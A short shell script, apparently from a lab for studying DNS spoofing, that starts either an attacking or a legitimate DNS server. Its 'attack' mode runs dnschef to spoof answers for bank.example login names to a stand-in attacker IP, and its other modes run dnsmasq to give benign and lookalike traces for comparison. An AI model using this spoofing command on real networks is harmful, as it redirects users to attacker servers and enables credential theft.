#!/bin/sh
# attack: dnschef spoofs A answers for the bank names (fake IP 192.0.2.66, TEST-NET stand-in for the attacker's server);
#   other names are proxied to an unreachable upstream (no internet in the lab).
# benign: dnsmasq as the authoritative server of the same names (TTL 3600, as a zone would give).
# lookalike: dnsmasq with its defaults (local-ttl 0): answers from its host records with TTL 0 (informational trace).
mode="${1:-attack}"
case "$mode" in
  attack) exec python3 /opt/dnschef/dnschef.py -i 0.0.0.0 --fakeip 192.0.2.66 --fakedomains bank.example,www.bank.example,login.bank.example --nameservers 192.0.2.1 -q ;;
  benign) exec dnsmasq -k -d --no-resolv --no-hosts --local-ttl=3600 --auth-ttl=3600 --host-record=bank.example,192.0.2.10 --host-record=www.bank.example,192.0.2.10 --host-record=login.bank.example,192.0.2.11 --host-record=mail.bank.example,192.0.2.12 ;;
  lookalike) exec dnsmasq -k -d --no-resolv --no-hosts --host-record=bank.example,192.0.2.10 --host-record=www.bank.example,192.0.2.10 --host-record=login.bank.example,192.0.2.11 --host-record=mail.bank.example,192.0.2.12 ;;
  *) echo "unknown mode $mode" >&2; exit 2;;
esac
